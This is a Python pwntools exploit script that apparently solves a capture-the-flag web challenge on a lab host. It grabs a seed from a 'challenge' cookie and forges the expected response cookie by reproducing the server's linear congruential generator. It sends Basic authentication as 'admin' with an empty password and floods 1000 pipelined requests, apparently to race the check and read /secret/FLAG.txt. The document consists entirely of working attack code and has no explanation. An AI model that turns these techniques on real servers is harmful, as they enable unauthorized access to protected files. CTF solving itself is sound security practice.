from pwn import *
import re

HOST = "up.zoolab.org"
PORT = 10933
TARGET_PATH = "/secret/FLAG.txt"
# Base64 for "admin:" (admin with an empty password)
AUTH_BASIC_ADMIN_EMPTY_PASS = "YWRtaW46"
COOKIE_MULTIPLIER = 6364136223846793005
MAX_ATTEMPTS = 100

def calculate_expected_cookie(reqseed_val):
    x2 = (reqseed_val * COOKIE_MULTIPLIER + 1) & 0xFFFFFFFFFFFFFFFF
    return x2 >> 33

def get_initial_reqseed(conn):
    http_request_initial = f"GET {TARGET_PATH} HTTP/1.1\r\n"
    http_request_initial += f"Host: {HOST}\r\n"
    http_request_initial += f"Connection: keep-alive\r\n"
    http_request_initial += "\r\n"

    conn.send(http_request_initial.encode())
    response_bytes = conn.recvuntil(b"\r\n\r\n")

    response_str = response_bytes.decode('utf-8', errors='ignore')
    reqseed_match = re.search(r"Set-Cookie: challenge=(\d+);", response_str)

    if not reqseed_match:
        log.failure("Could not find reqseed in response.")
        return None

    reqseed = int(reqseed_match.group(1))
    log.success(f"Retrieved reqseed: {reqseed}")
    return reqseed

def attempt_flag_read(conn, expected_cookie_val):
    auth_header = f"Authorization: Basic {AUTH_BASIC_ADMIN_EMPTY_PASS}\r\n"
    cookie_header = f"Cookie: response={expected_cookie_val}\r\n"
    
    http_request_exploit = f"GET {TARGET_PATH} HTTP/1.1\r\n"
    http_request_exploit += f"Host: {HOST}\r\n"
    http_request_exploit += auth_header
    http_request_exploit += cookie_header
    http_request_exploit += f"Connection: keep-alive\r\n"
    http_request_exploit += "\r\n"
    
    for i in range(1000):
        conn.send(http_request_exploit.encode())

    response = conn.recvall(timeout=2)
    response_str = response.decode('utf-8', errors='ignore')
    flag_match = re.search(r"FLAG\{.*\}", response_str)

    if flag_match:
        print("=== FLAG FOUND ===")
        print(flag_match.group(0))
    else:
        log.failure("Failed to retrieve the flag.")

if __name__ == "__main__":
    conn = remote(HOST, PORT)
    reqseed = get_initial_reqseed(conn)

    if reqseed is None:
        conn.close()
        exit(1)
        
    calculated_cookie = calculate_expected_cookie(reqseed)
    log.info(f"Calculated target cookie value: {calculated_cookie}")

    attempt_flag_read(conn, calculated_cookie)
    conn.close()
